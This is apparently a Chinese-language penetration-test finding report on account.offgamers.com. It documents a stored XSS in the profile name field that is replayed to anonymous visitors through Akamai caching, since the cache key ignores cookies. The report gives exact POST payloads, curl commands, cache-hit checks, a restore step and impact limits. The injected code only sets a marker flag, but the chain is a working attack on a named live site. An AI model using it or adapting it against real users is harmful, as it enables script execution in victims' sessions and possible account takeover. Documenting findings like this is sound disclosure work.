# account.offgamers.com 资料页姓名 → 内联 JS 存储型 output encoding validation（经 Akamai 无 Cookie 缓存键跨主体回放）

## 0. 一句话
资料字段只做了 HTML 上下文编码（属性里是 `&quot;`），未做 JS 上下文编码；把它拼进内联脚本的 `username: "..."` 后，`"` 直接闭合字符串。再把「登录态 404 页 + 随机 `.js` 后缀」交给 Akamai 边缘缓存（缓存键不含 Cookie），匿名第三方就能取回同一份含我方脚本的响应，在 account 源下执行。

## 1. 前置
- 一个已注册并通过 device PIN 的账号（用于写入与触发；本环境自建 customers_id=9968406）。
- 该账号的 `_csrf`（88 字符）与完整 `ProfileForm`/`AddressForm` 字段集 —— 从 `GET /profile/index` 页面抄。
- 出口可达 Akamai IPv6 边缘；curl 一律 `--noproxy '*'`，建议 `--resolve account.offgamers.com:443:<边缘IPv6>` 钉死边缘，否则 DNS/代理会产生假 MISS。
- 缓存分片按源 /64：A、B 必须同协议族、同 /64 下不同 /128；跨 IPv4↔IPv6 必 MISS。

## 2. 写入
```http
POST /profile/index HTTP/2
Host: account.offgamers.com
Content-Type: application/x-www-form-urlencoded
Origin: https://account.offgamers.com
Referer: https://account.offgamers.com/profile/index
Cookie: OGMAUTHV1=...; sa[dc]=...

_csrf=<88字符>&returnUrl=profile/index
&ProfileForm[customers_firstname]=Zzq"+(zzqFlag=1)+"
&ProfileForm[customers_lastname]=Denholm
&ProfileForm[customers_gender]=&ProfileForm[customers_dob]=
&AddressForm[entry_street_address]=&AddressForm[entry_suburb]=
&AddressForm[entry_city]=&AddressForm[entry_state]=
&AddressForm[entry_postcode]=&AddressForm[entry_country_id]=
&AddressForm[entry_zone_id]=
```
→ `302 Location: /profile/index`

**坑**：`AddressForm` 任一字段缺失时返回 200 重渲染页面，但不落库。

## 3. 落库判据（选点）
```bash
curl -6 --noproxy '*' -H 'Cookie: OGMAUTHV1=...; sa[dc]=...' \
  https://account.offgamers.com/profile/index -o prof.html
```
200 / 45043B，页面里同时看到两种形态：
- HTML 属性：`value="Zzq&quot;+(zzqFlag=1)+&quot;"`
- 内联 JS：`username: "Zzq"+(zzqFlag=1)+" Denholm"`  ← 双引号原样，未转义

**只有内联 JS 上下文可控才算成立**；HTML 属性被实体化说明服务端有基础编码，换个 sink 再试或换字段。

## 4. 让源站渲染登录态错误页并进缓存（MISS）
```bash
curl -6 --noproxy '*' --resolve account.offgamers.com:443:2600:1402:b800:54::17c0:e5ae \
  -H 'Cookie: OGMAUTHV1=...; sa[dc]=...' -D a.hdr -o a.body \
  'https://account.offgamers.com/profile.<rand>.js'
```
- `HTTP/2 404`，`21278B`，`server-timing: cdn-cache; desc=MISS`
- body 含 payload ×4、`User ID: 9968406` ×3
- sha256 = `6929ec12b0e1aaab58d5d654c9b0eddd67d3d04ed3fa3b9428a7077fff3ea9a4`（本环境样本）

关键：**必须带会话 cookie**发起这一发，否则源站渲染的是匿名壳页，里面没有 username。

## 5. 匿名跨主体回放（HIT）
```bash
# 无 Cookie，另一 IPv6 /64（2a01:e5c0:f46e:2::1），同一 URL
curl -6 --noproxy '*' --resolve account.offgamers.com:443:<同一边缘IP> \
  -D n.hdr -o n.body 'https://account.offgamers.com/profile.<rand>.js'
```
判据（三条同时成立）：
1. `server-timing: cdn-cache; desc=HIT`
2. 大小相同、sha256 与 `a.body` 逐字节一致
3. `n.hdr` 里没有 `Vary: Cookie`

本环境实测 0.37s 后取回，desc=HIT、同 sha、payload×4、`9968406`×3 ⇒ 缓存键不含 Cookie（存在性或值都不算）。

## 6. 执行判定（不依赖真实浏览器）
从匿名 HIT 副本里抽出内联 `<script>`，Node `vm` 注入 `document`/`window`/`location` 桩按序执行：
```json
{"zzqFlag_global":1,"zzqFlag_win":1,"pwUsername":"Zzq1 Denholm","pwUserId":"9968406"}
```
`window.zzqFlag===1` 即证明在 account 源上下文执行了攻击者控制的 JS 表达式。

## 7. 复原
```http
POST /profile/index   # 同全量字段，ProfileForm[customers_firstname]=Marcus
```
→ 302；`GET /profile/index` → 200/44959B，`zzqFlag` 出现 0 次、`avatar-text=Marcus`、`"name": "Marcus Denholm"`。

## 8. 影响边界
- 已证：匿名第三方可在 `account.offgamers.com` 源上下文执行任意我方 JS（同源，可读该源下非 HttpOnly cookie / localStorage / DOM）。
- 未证：未用第二自建账号在真实浏览器验证「已登录第三方打开链接后会话/PII 被读走」——B 登录需口令 + device PIN，超出该意图预算；会话劫持按同源执行能力推断，报稿需注明推断未实测。
- 缓存窗口很短（本环境实测 ≤5s 内取回；同一随机 URL 需抢时间），加上受害者需在窗口内打开该 URL，实战需预置诱饵链接并配合时序。

## 9. 关联机制
同 task 的 `akamai-static-extension-cache-cookie-unkeyed-csrf-token-repl`（finding#179）记录的是同一「.js/.css 后缀 + Cookie 不进缓存键」的 Akamai 缓存原语，sink 是 CSRF token 回放；本条是把它当**投递通道**去回放一个存储型输出编码缺陷。两条可互相引用：先证缓存原语（MISS→HIT 同 sha），再找可被缓存的、含用户可控内容的登录态页面。

## 10. 失败排查表
| 现象 | 原因 |
|---|---|
| POST 200 但不落库 | 缺 AddressForm 字段 / _csrf 旧 |
| 落库了但内联 JS 没有 payload | 只编码了 HTML 上下文，换字段或换页面模板 |
| 触发那发 desc=MISS 但 body 无 username | 未带会话 cookie |
| 第二发仍 MISS | 跨 IPv4/IPv6、跨 /64，或 URL 随机段不同 |
| desc=HIT 但 sha 不同 | 命中匿名壳页旧对象（URL 被匿名先污染），换新随机段重来 |
| server-timing 头缺失 | 走了代理，加 `--noproxy '*'` |